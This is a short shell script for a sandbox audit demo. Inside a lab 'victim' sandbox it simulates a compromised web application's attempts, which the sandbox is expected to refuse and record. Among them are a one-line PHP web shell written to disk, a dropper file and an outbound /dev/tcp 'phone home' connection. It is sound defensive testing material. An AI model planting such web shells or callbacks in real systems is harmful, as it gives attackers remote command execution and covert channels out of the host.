# Runs ON the Shirudo test target: what a compromised web application tries, inside the lab sandbox `victim`
# (policy bit 4 of app-sandbox-audit: /opt/shirudo-victim/runner and every task it starts).  Each line is refused and recorded.
mkdir -p /opt/shirudo-victim /tmp/shirudo-demo
[ -x /opt/shirudo-victim/runner ] || cp /bin/bash /opt/shirudo-victim/runner      # must exist BEFORE the upatch loads: the load labels it
cd /tmp/shirudo-demo
/opt/shirudo-victim/runner -c '
  /usr/bin/id            >/dev/null 2>&1      # run a program the sandbox does not allow
  echo "<?php system(\$_GET[c]); ?>" > /tmp/shirudo-demo/shell.php 2>/dev/null   # drop a web shell
  : > /tmp/shirudo-demo/dropper.sh 2>/dev/null                                   # drop a script
  exec 3<>/dev/tcp/8.8.8.8/53 2>/dev/null                                        # phone home to a public address
  exec 4<>/dev/tcp/127.0.0.1/9 2>/dev/null                                       # loopback is allowed: not a refusal
  echo "sandboxed run finished"
'
